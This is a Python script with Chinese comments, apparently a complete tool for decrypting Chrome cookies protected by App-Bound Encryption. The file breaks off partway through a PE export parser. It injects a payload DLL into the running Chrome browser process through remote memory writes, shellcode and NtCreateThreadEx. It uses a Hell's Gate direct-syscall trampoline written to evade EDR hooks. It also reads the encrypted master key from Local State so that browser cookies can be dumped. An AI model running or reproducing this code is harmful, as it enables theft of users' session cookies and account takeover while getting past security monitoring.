"""
all_in_one.py — Chrome ABE (App-Bound Encryption) Cookie 解密器 完整单文件版
=============================================================================

【项目目的】
    Chrome 127+ 引入了 App-Bound Encryption (ABE) 机制：
      - Cookie 的加密密钥不再用普通 DPAPI 保护，
      - 而是用一个运行在 SYSTEM 权限下的 IElevator2 COM 服务加密，
      - 该服务会验证调用者是否是正版 Chrome 进程。
    本工具通过将 payload_dll.dll 注入到真正的 Chrome 进程内部，
    让 Chrome 自己去调用 IElevator2::DecryptData，
    从而绕过进程身份验证，拿到明文 AES-256 主密钥，
    最终解密本地 Cookies SQLite 数据库。

【免责声明】
    本工具仅供安全研究、渗透测试授权场景使用。
    未经授权对他人设备运行属于违法行为。

【运行前提】
    1. payload_dll.dll 已编译完成（见 PAYLOAD_DLL 路径常量）
    2. Chrome 正在运行（需要 Browser 主进程）
    3. 以管理员权限运行本脚本
    4. 安装：pip install pycryptodome

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

                        ┌─────────────────────────────────────────────────────┐
                        │                    注入流程图                        │
                        │                                                     │
                        │  Python进程(Admin)          Chrome进程              │
                        │       │                         │                   │
                        │       ├─VirtualAllocEx──────────►│ 分配RW内存       │
                        │       ├─WriteProcessMemory──────►│ 写入DLL路径+参数 │
                        │       ├─VirtualAllocEx──────────►│ 分配RWX内存      │
                        │       ├─WriteProcessMemory──────►│ 写入shellcode    │
                        │       ├─NtCreateThreadEx────────►│ 执行shellcode    │
                        │       │                         │   └─LoadLibraryW  │
                        │       │                         │   └─DLL加载完成   │
                        │       ├─ReadProcessMemory───────◄│ 读取hModule地址  │
                        │       ├─NtCreateThreadEx────────►│ 执行PayloadEntry │
                        │       │                         │   └─CoCreateInstance
                        │       │                         │   └─IElevator2   │
                        │       │                         │   └─DecryptData  │
                        │       │                         │   └─句柄复制      │
                        │       │                         │   └─读Cookies DB  │
                        │       ◄─命名管道─────────────────│ 返回key+cookies  │
                        │       └─AES-256-GCM解密          │                  │
                        └─────────────────────────────────────────────────────┘

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

                        【远程内存布局示意图（Stage 1 分配）】

   remote_data (PAGE_READWRITE)
   ┌─────────────────────────────────────────────────────────────────────┐
   │ offset 0          : dllPath (UTF-16LE, 含 null 结尾符)              │
   │                     例如 "C:\\Temp\\crdec_py_1234.dll\0"            │
   │ offset +len(path) : pipeName (UTF-16LE, 含 null 结尾符)             │
   │                     例如 "\\\\.\\pipe\\mojo.1234.5678.ABCD.chrome\0" │
   │ offset +len(pipe) : encKeyLen (4 bytes, little-endian DWORD)        │
   │ offset +4         : encKeyBytes (encKeyLen bytes, raw cipher)       │
   │ +len(encKey)+0x100: hModule slot (8 bytes) — Stage1 shellcode写此处 │
   │                   : GetLastError slot (8 bytes)                     │
   └─────────────────────────────────────────────────────────────────────┘

   remote_sc (PAGE_EXECUTE_READWRITE)
   ┌─────────────────────────────────────────────────────────────────────┐
   │ Stage1 shellcode: sub rsp,0x28 / mov rcx,dllPath / call LoadLibW   │
   │                   add rsp,0x28 / mov [r11],rax / ret               │
   └─────────────────────────────────────────────────────────────────────┘

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

                        【v20 Cookie 密文格式】

   encrypted_value 字段结构（Chrome 127+ App-Bound Encryption）：
   ┌──────┬──────────────┬──────────────────────┬──────────┐
   │ 标记  │   IV (随机)  │      密文内容         │  认证标签 │
   │ 3字节 │   12 字节    │   len - 3 - 12 - 16   │  16 字节  │
   │"v20" │  AES-GCM Nonce│  AES-256-GCM ciphertext│ GCM Tag  │
   └──────┴──────────────┴──────────────────────┴──────────┘

   blob[0:3]   = b'v20' 或 b'v10' 或 b'v11'（版本标记）
   blob[3:15]  = IV（12 字节 nonce，每条 cookie 唯一）
   blob[15:-16]= 密文（AES-256-GCM 加密的 cookie 明文值）
   blob[-16:]  = GCM 认证标签（完整性验证，16 字节）

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

                        【命名管道协议】

   Payload DLL 通过命名管道向 Python 进程发送数据，格式如下：
   ┌────────────┬────────────┬────────────────┬───────────────┬────────────────────┐
   │ HR (4B)    │ keyLen(4B) │ key (keyLen B) │ cookiesLen(4B)│ cookiesData (N B)  │
   │ HRESULT    │ 密钥长度   │ 明文 AES 主密钥 │ Cookies DB 大小│ SQLite 文件原始字节 │
   │ 0=成功     │ 通常32字节  │ AES-256 原始字节│               │                    │
   └────────────┴────────────┴────────────────┴───────────────┴────────────────────┘

"""

# ──────────────────────────────────────────────────────────────────────────────
# 标准库导入
# ──────────────────────────────────────────────────────────────────────────────
import argparse        # 命令行参数解析
import base64          # 用于 base64 解码 Local State 中的加密密钥
import ctypes          # 核心：调用 Windows API 和内存操作
import ctypes.wintypes as wt  # Windows 常用类型：HANDLE, DWORD, BOOL 等
import json            # 序列化输出的 JSON cookie 文件
import os              # 文件路径、环境变量
import re              # 正则表达式：从 Local State 中提取密钥字段
import struct          # 二进制数据打包/解包（PE 解析、管道协议）
import sys             # sys.exit() 报错退出
import tempfile        # 获取系统临时目录路径
import threading       # （备用）如需异步处理管道
import time            # （备用）延时等待

from ctypes import byref, c_void_p  # 常用 ctypes 辅助：取引用、空指针类型

# ──────────────────────────────────────────────────────────────────────────────
# 第三方库：pycryptodome 提供 AES-GCM 解密能力
# ──────────────────────────────────────────────────────────────────────────────
try:
    from Crypto.Cipher import AES
    # AES.MODE_GCM — AES-256-GCM 认证加密模式
    # Chrome 使用此模式，nonce=IV(12字节)，tag=最后16字节
except ImportError:
    sys.exit("缺少依赖：请运行 pip install pycryptodome")


# ══════════════════════════════════════════════════════════════════════════════
# 全局路径常量
# ══════════════════════════════════════════════════════════════════════════════

# payload_dll.dll 路径 —— 已编译的注入载荷，包含 PayloadEntry 导出函数
# PayloadEntry 的功能：
#   1. 通过 CoCreateInstance 调用 IElevator2 COM 服务
#   2. 调用 IElevator2::DecryptData 解密 ABE 密钥
#   3. 打开 Chrome Cookies SQLite 文件
#   4. 通过命名管道将密钥 + Cookie 数据发回 Python 进程
PAYLOAD_DLL   = r"D:\ClaudeCode-Home\JoyAI\abe_decrypt\bin\payload_dll.dll"

# Chrome 用户数据目录
USER_DATA     = os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data")

# Local State 文件：JSON 格式，包含 app_bound_encrypted_key 字段
# 该字段是 Base64 编码的 DPAPI+IElevator2 双重加密的 AES 主密钥
LOCAL_STATE   = os.path.join(USER_DATA, "Local State")

# 解密结果的 JSON 输出路径（默认导出全部 cookie）
OUT_JSON      = os.path.join(tempfile.gettempdir(), "chrome_cookies.json")


# ══════════════════════════════════════════════════════════════════════════════
# Win32 API 加载 & 常量定义
# ══════════════════════════════════════════════════════════════════════════════

# 加载 Windows DLL（ctypes.windll 使用 stdcall 调用约定；
# 注意：64位 Windows 上 stdcall 和 cdecl 实际相同，均为 Microsoft x64 ABI）
k32   = ctypes.windll.kernel32   # kernel32.dll：进程/内存/线程管理
ntdll = ctypes.windll.ntdll      # ntdll.dll：NT 原生 API，系统调用入口


# ── 进程权限标志 ───────────────────────────────────────────────────────────────
# PROCESS_ALL_ACCESS：以最高权限打开目标进程
# 包含 PROCESS_VM_READ/WRITE/OPERATION、PROCESS_CREATE_THREAD 等所有权限
PROCESS_ALL_ACCESS     = 0x1F0FFF

# ── 内存分配标志 ───────────────────────────────────────────────────────────────
# MEM_COMMIT | MEM_RESERVE：一次性提交并预留内存（最常用组合）
MEM_COMMIT_RESERVE     = 0x3000

# 内存保护类型
PAGE_EXECUTE_READWRITE = 0x40   # 可执行 + 可读写（shellcode 必须）
PAGE_READWRITE         = 0x04   # 仅可读写（数据区，更安全）

# 释放内存标志
MEM_RELEASE            = 0x8000  # 释放 VirtualAllocEx 分配的整块内存

# 无限等待
INFINITE               = 0xFFFFFFFF

# ── 命名管道标志 ───────────────────────────────────────────────────────────────
# PIPE_ACCESS_INBOUND：管道方向为"入站"（DLL 写数据 → Python 读数据）
PIPE_ACCESS_INBOUND    = 0x1

# FILE_FLAG_OVERLAPPED：异步 I/O 模式
# 【为什么必须用 OVERLAPPED？】
#   ConnectNamedPipe() 在同步模式下是阻塞的，会卡死 Python 主线程。
#   使用 OVERLAPPED 后，ConnectNamedPipe 立即返回，
#   我们用 WaitForSingleObject(hEvent, timeout) 等待连接事件，
#   这样可以设置超时，避免无限等待。
FILE_FLAG_OVERLAPPED   = 0x40000000

# 字节流管道（不分消息边界）
PIPE_TYPE_BYTE         = 0
# 同步读取模式（等待数据可用）
PIPE_WAIT              = 0

# ERROR_PIPE_CONNECTED (535)：
# 【竞争条件说明】
#   ConnectNamedPipe 调用前，Chrome DLL 可能已经连上了管道。
#   此时 ConnectNamedPipe 会失败并返回 ERROR_PIPE_CONNECTED，
#   这不是真正的错误，而是"客户端已提前连接"的通知。
#   我们应将此情况视为成功（直接继续读取数据）。
ERROR_PIPE_CONNECTED   = 535


def vp(addr):
    """
    将整数地址包装成 ctypes.c_void_p，用于传递给 Win32 API。

    【为什么需要这个函数？】
    ctypes 在调用 Win32 API 时，整数会被截断为 32 位（ctypes 默认行为）。
    而 64 位地址需要 8 字节表示，必须显式用 c_void_p 包装才能正确传递。

    例如：
        k32.WriteProcessMemory(hProc, 0x7FF800001000, ...)  # 错误：地址被截断
        k32.WriteProcessMemory(hProc, vp(0x7FF800001000), ...)  # 正确
    """
    return ctypes.c_void_p(addr)


# ══════════════════════════════════════════════════════════════════════════════
# 函数 1：init_direct_syscall() —— Hell's Gate 直接系统调用
# ══════════════════════════════════════════════════════════════════════════════
def init_direct_syscall():
    """
    实现 Hell's Gate 技术，直接调用 NtCreateThreadEx 系统调用，
    绕过 EDR/AV 对 ntdll.dll 导出函数的用户态 Hook。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【什么是 Hell's Gate？为什么不直接调用 NtCreateThreadEx？】

    ntdll.dll 中的 Nt* 函数是用户态到内核态的"大门"。
    它们的正常代码形如：
        NtCreateThreadEx:
            4C 8B D1          mov r10, rcx
            B8 C7 00 00 00    mov eax, 0xC7   ; ← SSN（系统服务号）
            0F 05             syscall
            C3                ret

    EDR (Endpoint Detection & Response) 软件为了监控这些调用，
    会在 ntdll.dll 加载到内存后，将这些函数的开头几字节替换成 JMP 指令，
    跳到 EDR 自己的监控代码，记录调用参数，再决定是否放行。

    Hell's Gate 的核心思路：
        1. 直接读取 ntdll 中 NtCreateThreadEx 的字节码，
           从中提取 SSN（系统服务号，即 mov eax 后面的数字）
        2. 在堆上自己构建一段 shellcode（叫 trampoline，跳板），
           直接执行 syscall 指令，跳过 EDR 的 JMP Hook
        3. 这样调用永远不经过 EDR 的 Hook 代码

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【SSN（System Service Number）是什么？】

    Windows 内核维护一张 SSDT（System Service Descriptor Table），
    每个系统调用函数对应一个唯一的索引号（SSN）。
    CPU 执行 syscall 指令时，会读取 eax 寄存器中的 SSN，
    查表跳到对应的内核函数。

    SSN 的值在不同 Windows 版本中不同：
        Windows 10 1903:  NtCreateThreadEx = 0xBD
        Windows 10 21H2:  NtCreateThreadEx = 0xC7
        Windows 11 24H2:  NtCreateThreadEx = 0xD6（举例，具体查真实值）

    所以我们不能硬编码 SSN，必须运行时从 ntdll 中动态读取。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么扫描 B8 xx xx 00 00 模式？】

    "mov eax, SSN" 的 x86 机器码是：
        B8 [4字节立即数，小端序]
    由于 SSN 通常小于 0x1000（最大约 4096 个系统调用），
    其高两字节总是 00 00。
    所以特征是：fn[i] == 0xB8 且 fn[i+2] == 0x00 且 fn[i+3] == 0x00

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【syscall;ret gadget (0F 05 C3) 是什么？为什么跳进 ntdll？】

    直接在 trampoline 里写 "0F 05 C3" 也能工作，但有些 EDR 会扫描
    非 ntdll 内存中的 syscall 指令（因为合法代码不该在那里执行 syscall）。
    通过跳到 ntdll 内部的 "syscall;ret" 序列，执行位置看起来合法，
    可以规避部分基于内存扫描的检测。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么 trampoline 必须在可执行内存中？】

    CPU 执行指令时，会检查当前 EIP/RIP 指向的内存页的 NX（No-eXecute）位。
    如果页面没有 PAGE_EXECUTE 权限（如普通 PAGE_READWRITE），
    CPU 会触发 #PF（页错误），操作系统将其处理为访问违规，进程崩溃。
    所以 VirtualAlloc 必须用 PAGE_EXECUTE_READWRITE。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【WINFUNCTYPE 声明：为什么所有句柄都用 c_void_p 而非 wt.HANDLE？】

    ctypes.wintypes.HANDLE 在 Python 中被映射为 c_void_p，
    但如果在 64 位系统上使用某些 ctypes 类型，
    传参时可能发生类型截断（尤其是 c_ulong vs c_size_t 混用时）。
    明确使用 c_void_p 可以保证所有指针/句柄参数都以 8 字节传递，
    不会被意外截断为 4 字节（这在 32/64 位混用场景中是常见 bug）。

    返回：
        NtCreateThreadEx — 可调用的 ctypes 函数对象，
        调用签名与 Windows 原生 NtCreateThreadEx 完全一致。
    """

    # ── 步骤 1：读取 NtCreateThreadEx 函数的前 32 字节机器码 ──────────────────
    # ctypes.cast 将函数指针转换为指向 32 字节数组的指针
    # .contents 解引用该指针，得到实际字节内容
    fn = bytes(ctypes.cast(
        ctypes.windll.ntdll.NtCreateThreadEx,          # 函数地址
        ctypes.POINTER(ctypes.c_byte * 32)             # 视为指向32字节数组的指针
    ).contents)
    # fn 现在是 NtCreateThreadEx 函数开头的 32 个字节的 bytes 对象

    # ── 步骤 2：从字节码中提取 SSN ────────────────────────────────────────────
    # 扫描前 28 字节（留出足够余量），寻找 B8 xx xx 00 00 模式
    ssn = None
    for i in range(28):
        # 条件1：0xB8 = "mov eax, imm32" 的操作码
        # 条件2：SSN 的高16位必须为 0（SSN < 0x1000）
        if fn[i] == 0xB8 and fn[i+2] == 0x00 and fn[i+3] == 0x00:
            # struct.unpack_from("<H", fn, i+1) 以小端序读取 i+1 处的 2 字节
            # 这就是 SSN 的低 16 位（实际上就是完整 SSN，因为高位全是0）
            ssn = struct.unpack_from("<H", fn, i+1)[0]
            break

    if ssn is None:
        # SSN 提取失败，可能是 EDR 已经破坏了函数开头（Hook 导致特征消失）
        # 此时可考虑 Halo's Gate（扫描相邻函数）或从磁盘读取 ntdll
        raise RuntimeError("无法提取 NtCreateThreadEx SSN（可能被 EDR Hook 覆盖）")

    # ── 步骤 3：在 ntdll 中搜索 syscall;ret gadget (0F 05 C3) ─────────────────
    # 获取 ntdll.dll 在当前进程中的加载基址
    # ntdll._handle 是 ctypes 内部保存的模块句柄（HMODULE），本质是基址
    base = ctypes.cast(ctypes.windll.ntdll._handle, ctypes.c_void_p).value

    gadget = None
    # 扫描 ntdll 前 0x500000 字节（约 5MB，足够覆盖整个 ntdll）
    for i in range(0x500000):
        # 从地址 base+i 处读取 3 字节，检查是否为 0F 05 C3
        chunk = (ctypes.c_byte * 3).from_address(base + i)
        if bytes(chunk) == b'\x0f\x05\xc3':
            gadget = base + i   # 找到 gadget 地址
            break

    if not gadget:
        raise RuntimeError("在 ntdll 中未找到 syscall;ret gadget")

    # ── 步骤 4：构建 trampoline（跳板）shellcode ───────────────────────────────
    #
    # x64 Windows 系统调用约定：
    #   - 第一个参数在 rcx（被 syscall 指令的前置序列保存到 r10）
    #   - 其余参数：rdx, r8, r9，然后是栈上
    #   - eax = SSN（系统调用号）
    #
    # trampoline 结构：
    #   4C 8B D1              mov r10, rcx        ; 保存第1参数（syscall 规定）
    #   B8 xx xx 00 00        mov eax, <SSN>      ; 加载系统调用号
    #   FF 25 00 00 00 00     jmp [rip+0]         ; 间接跳转到 gadget 地址
    #   <8字节 gadget 地址>                        ; gadget = syscall;ret 在ntdll中
    #
    # 执行流：trampoline → syscall(ntdll内) → ret → 调用者

    stub = bytearray()

    # mov r10, rcx (3 字节)
    # 系统调用前必须将 rcx（第1参数）复制到 r10
    # 因为 syscall 指令会覆盖 rcx（用于保存返回地址），
    # 内核通过 r10 访问第1个用户态参数
    stub += b'\x4c\x8b\xd1'

    # mov eax, SSN (5 字节: B8 + 4字节小端序)
    stub += b'\xb8' + struct.pack('<I', ssn)

    # jmp [rip+0] (6 字节: FF 25 + 4字节偏移 = 0，即下一个 8 字节就是目标地址)
    # 这是 x64 间接跳转：[rip+offset] 处存放目标地址，然后跳去
    stub += b'\xff\x25\x00\x00\x00\x00'

    # 紧随其后的 8 字节就是 gadget 的绝对地址（小端序 QWORD）
    stub += struct.pack('<Q', gadget)

    # ── 步骤 5：将 trampoline 写入可执行内存 ──────────────────────────────────
    k32.VirtualAlloc.restype = ctypes.c_void_p   # 返回值是指针，必须声明
    mem = k32.VirtualAlloc(
        None,               # 让系统自动选择地址
        len(stub),          # 分配刚好够用的空间
        MEM_COMMIT_RESERVE, # 立即提交物理内存
        PAGE_EXECUTE_READWRITE  # 可执行（CPU 可以跳入执行）
    )
    if not mem:
        raise RuntimeError("VirtualAlloc 为 syscall trampoline 分配内存失败")

    # 将 stub 字节码复制到分配的内存
    ctypes.memmove(mem, bytes(stub), len(stub))

    # ── 步骤 6：创建可调用的 ctypes 函数对象 ──────────────────────────────────
    #
    # WINFUNCTYPE 声明参数类型，使 ctypes 知道如何传参：
    #
    # NtCreateThreadEx 原型（Windows 内核文档）：
    #   NTSTATUS NtCreateThreadEx(
    #       OUT PHANDLE             ThreadHandle,        // c_void_p（写入句柄）
    #       IN  ACCESS_MASK         DesiredAccess,       // DWORD
    #       IN  POBJECT_ATTRIBUTES  ObjectAttributes,    // c_void_p（可为 NULL）
    #       IN  HANDLE              ProcessHandle,       // c_void_p（进程句柄）
    #       IN  PVOID               StartRoutine,        // c_void_p（线程入口）
    #       IN  PVOID               Argument,            // c_void_p（参数）
    #       IN  ULONG               CreateFlags,         // ULONG（0=正常创建）
    #       IN  SIZE_T              ZeroBits,            // c_size_t（一般为0）
    #       IN  SIZE_T              StackSize,           // c_size_t（0=默认）
    #       IN  SIZE_T              MaximumStackSize,    // c_size_t（0=默认）
    #       IN  PPS_ATTRIBUTE_LIST  AttributeList        // c_void_p（可为 NULL）
    #   );
    #
    # 返回值：NTSTATUS (c_long) — 0 表示成功

    NtCreateThreadEx = ctypes.WINFUNCTYPE(
        ctypes.c_long,           # 返回值：NTSTATUS（有符号 32 位）
        c_void_p,                # ThreadHandle：PHANDLE（输出，指向句柄的指针）
        wt.DWORD,                # DesiredAccess：通常 0x1FFFFF（THREAD_ALL_ACCESS）
        c_void_p,                # ObjectAttributes：通常 NULL
        c_void_p,                # ProcessHandle：目标进程句柄
        c_void_p,                # StartRoutine：线程函数入口地址（远程进程中）
        c_void_p,                # Argument：传给线程函数的参数
        wt.ULONG,                # CreateFlags：0 = 正常启动（不挂起）
        ctypes.c_size_t,         # ZeroBits：虚拟地址约束，通常 0
        ctypes.c_size_t,         # StackSize：线程栈大小，0 = 使用默认值（1MB）
        ctypes.c_size_t,         # MaximumStackSize：最大栈大小，0 = 默认
        c_void_p,                # AttributeList：扩展属性，通常 NULL
    )(mem)   # (mem) 使用 trampoline 的地址作为函数入口

    print(f"[+] NtCreateThreadEx SSN={ssn:#x}, gadget=0x{gadget:016X}")
    return NtCreateThreadEx


# ══════════════════════════════════════════════════════════════════════════════
# 函数 2：find_chrome_browser_pid() —— 定位 Chrome 浏览器主进程
# ══════════════════════════════════════════════════════════════════════════════
def find_chrome_browser_pid():
    """
    从所有运行的进程中找到 Chrome 浏览器主进程（Browser Process）的 PID。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【Chrome 多进程架构说明】

    Chrome 使用多进程架构，运行时会有多个 chrome.exe 进程：
        1. Browser Process（浏览器主进程）—— 我们需要这个
           - 管理所有其他子进程
           - 持有 IElevator2 COM 服务的访问权限
           - 其父进程是 explorer.exe 或启动它的非Chrome进程

        2. Renderer Process（渲染进程）
           - 每个 Tab/Frame 一个，沙盒隔离
           - 父进程 = Browser Process
           - 没有 IElevator2 访问权限

        3. GPU Process（GPU 进程）
           - 父进程 = Browser Process

        4. Utility Process（工具进程）
           - 各种辅助功能（网络、存储等）
           - 父进程 = Browser Process

        5. Extension Process（扩展进程）
           - 父进程 = Browser Process

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么浏览器主进程的父进程不是 chrome.exe？】

    子进程（Renderer、GPU 等）的父进程 PID 是 Browser Process 的 PID，
    而 Browser Process 本身是由用户（或 Explorer）启动的，
    其父进程是非 Chrome 进程（如 explorer.exe、cmd.exe 等）。

    所以识别方法：
        所有 chrome.exe 进程中，父进程不在 chrome.exe 列表里的，
        就是 Browser Process。

    算法：
        1. 枚举所有进程，记录 PID → 父PID 的映射
        2. 找到所有 chrome.exe 进程的 PID 列表
        3. 对每个 chrome PID，检查其父 PID 是否也在 chrome 列表里
        4. 父PID 不在 chrome 列表的，就是 Browser Process

    返回：
        int — Browser Process 的 PID，未找到返回 0
    """

    # ── 定义 PROCESSENTRY32W 结构体（Unicode 版本）─────────────────────────────
    # 对应 Windows SDK 中的 PROCESSENTRY32W 结构
    # CreateToolhelp32Snapshot + Process32FirstW/Process32NextW 使用此结构
    class PE32W(ctypes.Structure):
        _fields_ = [
            ("dwSize",              wt.DWORD),        # 结构体大小（必须初始化）
            ("cntUsage",            wt.DWORD),        # 引用计数（已废弃，始终0）
            ("th32ProcessID",       wt.DWORD),        # 进程 PID
            ("th32DefaultHeapID",   ctypes.c_size_t), # 默认堆 ID（已废弃）
            ("th32ModuleID",        wt.DWORD),        # 模块 ID（已废弃）
            ("cntThreads",          wt.DWORD),        # 进程的线程数
            ("th32ParentProcessID", wt.DWORD),        # 父进程 PID（关键字段）
            ("pcPriClassBase",      ctypes.c_long),   # 基础优先级
            ("dwFlags",             wt.DWORD),        # 标志（未使用）
            ("szExeFile",           ctypes.c_wchar * 260),  # 进程 EXE 文件名（MAX_PATH）
        ]

    # 创建进程快照（TH32CS_SNAPPROCESS = 0x2）
    # 快照是一个当前所有进程的静态副本，避免枚举时进程列表变化
    snap = k32.CreateToolhelp32Snapshot(0x2, 0)
    if snap == wt.HANDLE(-1).value:
        # INVALID_HANDLE_VALUE = -1，快照创建失败
        return 0

    entry = PE32W()
    entry.dwSize = ctypes.sizeof(PE32W)  # 必须在调用前设置 dwSize

    all_procs   = {}   # {PID: 父PID} 全进程映射
    chrome_pids = []   # 所有 chrome.exe 的 PID 列表

    # 获取第一个进程条目
    if k32.Process32FirstW(snap, byref(entry)):
        while True:
            # 记录 PID -> 父PID 映射（用于后续判断谁的父是chrome）
            all_procs[entry.th32ProcessID] = entry.th32ParentProcessID

            # 收集所有 chrome.exe 进程（不区分大小写）
            if entry.szExeFile.lower() == "chrome.exe":
                chrome_pids.append(entry.th32ProcessID)

            # 移动到下一个进程（返回 False 表示遍历结束）
            if not k32.Process32NextW(snap, byref(entry)):
                break

    k32.CloseHandle(snap)   # 释放快照句柄

    # 找 Browser Process：父进程不在 chrome 列表中的 chrome.exe
    for pid in chrome_pids:
        ppid = all_procs.get(pid, 0)   # 获取父PID（如果没有则为0）
        if ppid not in chrome_pids:
            # 父进程不是 chrome.exe，说明这是由外部启动的 Browser Process
            return pid

    # 如果无法区分（极少数情况），返回第一个 chrome 进程
    return chrome_pids[0] if chrome_pids else 0


# ══════════════════════════════════════════════════════════════════════════════
# 函数 3：read_enc_key() —— 从 Local State 读取加密的 ABE 密钥
# ══════════════════════════════════════════════════════════════════════════════
def read_enc_key():
    """
    读取 Chrome Local State 文件中的 app_bound_encrypted_key 字段。

    【Local State 文件结构】
    %LOCALAPPDATA%\\Google\\Chrome\\User Data\\Local State 是 JSON 格式文件，
    包含 Chrome 的全局配置和安全密钥。
    相关字段（简化）：
        {
          "os_crypt": {
            "app_bound_encrypted_key": "QVBQQ..."  ← Base64 编码
          }
        }

    【密钥的双重加密结构】
    Base64 解码后的原始字节结构：
        [4字节前缀][加密密钥主体]
        前缀通常是 b'APPB' 或 DPAPI 相关标记
        主体是 IElevator2 + DPAPI 双重加密的 AES-256 密钥

    注意：我们只需要去掉前 4 字节前缀，
    把剩余的加密数据传给 DLL 中的 IElevator2::DecryptData 解密。

    返回：
        bytes — 去掉前4字节前缀后的加密密钥数据
    """
    with open(LOCAL_STATE, "r", encoding="utf-8") as f:
        raw = f.read()

    # 用正则表达式提取 app_bound_encrypted_key 的值
    # 模式：允许冒号前后有空格，值是双引号内的非引号字符
    m = re.search(r'"app_bound_encrypted_key"\s*:\s*"([^"]+)"', raw)
    if not m:
        raise RuntimeError("在 Local State 中未找到 app_bound_encrypted_key 字段")

    # Base64 解码得到二进制密钥数据
    blob = base64.b64decode(m.group(1))
    print(f"[*] 加密密钥前缀: {blob[:4]!r}")   # 通常是 b'APPB'

    # 跳过前 4 字节（APPB/DPAPI 标记），返回实际加密数据
    return blob[4:]


# ══════════════════════════════════════════════════════════════════════════════
# 函数 4：get_export_rva() —— 从 PE 文件解析导出函数的 RVA
# ══════════════════════════════════════════════════════════════════════════════
def get_export_rva(dll_data: bytes, name: str) -> int:
    """
    从 PE 文件的原始字节数据中，查找指定导出函数的 RVA（相对虚拟地址）。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么需要这个函数？不能用 GetProcAddress 吗？】

    GetProcAddress(hModule, "PayloadEntry") 可以获取当前进程中已加载 DLL
    的函数地址，但我们需要的是 Chrome 进程中该 DLL 加载后的函数地址。

    流程：
        1. 在 Chrome 进程中调用 LoadLibraryW 加载 payload_dll.dll
        2. LoadLibraryW 返回 hModule（DLL 的基址，存放在 remote_hmodule_slot）
        3. 我们读回这个 hModule 值（64位地址）
        4. PayloadEntry 的最终地址 = hModule + PayloadEntry 的 RVA

    RVA 是相对于 DLL 基址的偏移量，在 DLL 磁盘文件中是固定的。
    GetProcAddress 在目标进程中无法使用，所以我们自己解析 PE 格式。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【PE 文件格式结构（简化）】

    偏移 0x00:  MZ 签名 (5A 4D，即 ASCII "MZ")
    偏移 0x3C:  e_lfanew — 指向 PE Header 的偏移量
    偏移 e_lfanew+0:   PE 签名 (50 45 00 00，即 "PE\\0\\0")
    偏移 e_lfanew+4:   COFF File Header（20字节）
    偏移 e_lfanew+24:  Optional Header（PE32+为240字节）
      +112:            Data Directory[0] = Export Directory RVA
    偏移 e_lfanew+24+opt_hdr_sz: Section Table

    Export Directory 结构（IMAGE_EXPORT_DIRECTORY）：
    +0:  Characteristics
    +4:  TimeDateStamp
    +8:  MajorVersion, MinorVersion
    +12: Name RVA
    +16: Base (ordinal base)
    +20: NumberOfFunctions
    +24: NumberOfNames       ← 我们读这个
    +28: AddressOfFunctions  ← 函数地址表 RVA
    +32: AddressOfNames      ← 函数名字表 RVA
    +36: AddressOfNameOrdinals ← 序号映射表 RVA

    查找算法：
        for i in range(NumberOfNames):
            name_rva = AddressOfNames[i]
            if name_at(name_rva) == target_name:
                ord = AddressOfNameOrdinals[i]
                func_rva = AddressOfFunctions[ord]
                return func_rva

    参数：
        dll_data: DLL 文件的原始字节（从磁盘读取，未加载）
        name:     要查找的导出函数名（如 "PayloadEntry"）

    返回：
        int — 函数的 RVA，如果未找到返回 0
    """

    # ── 验证 MZ 签名（DOS Header）─────────────────────────────────────────────
    dos_sig, = struct.unpack_from("<H", dll_data, 0)
    if dos_sig != 0x5A4D:   # 'MZ'
        return 0             # 不是有效的 PE 文件

    # ── 获取 PE Header 偏移（e_lfanew）────────────────────────────────────────
    # DOS Header 偏移 0x3C 处是指向 PE Header 的指针
    e_lfanew, = struct.unpack_from("<I", dll_data, 60)   # 60 = 0x3C

    # ── 验证 PE 签名 ──────────────────────────────────────────────────────────
    pe_sig, = struct.unpack_from("<I", dll_data, e_lfanew)
    if pe_sig != 0x4550:    # 'PE\0\0'
        return 0

    # ── 读取 COFF File Header 中的 SectionCount 和 OptionalHeader 大小 ────────
    # PE Header 布局：
    #   e_lfanew+0:  PE Signature (4)
    #   e_lfanew+4:  COFF FileHeader (20 bytes)
    #     +4:  NumberOfSections  ← 我们需要
    #     +16: SizeOfOptionalHeader ← 我们需要
    #   e_lfanew+24: Optional Header 开始
    num_sections, = struct.unpack_from("<H", dll_data, e_lfanew + 6)   # COFF +2 = NumberOfSections
    opt_hdr_sz,   = struct.unpack_from("<H", dll_data, e_lfanew + 20)  # COFF +16 = SizeOfOptionalHeader

    # ── 读取 Export Directory 的 RVA（Optional Header Data Directory[0]）──────
    # Optional Header 从 e_lfanew+24 开始
    # Data Directory[0]（Export Directory）在 Optional Header 偏移 +112 处
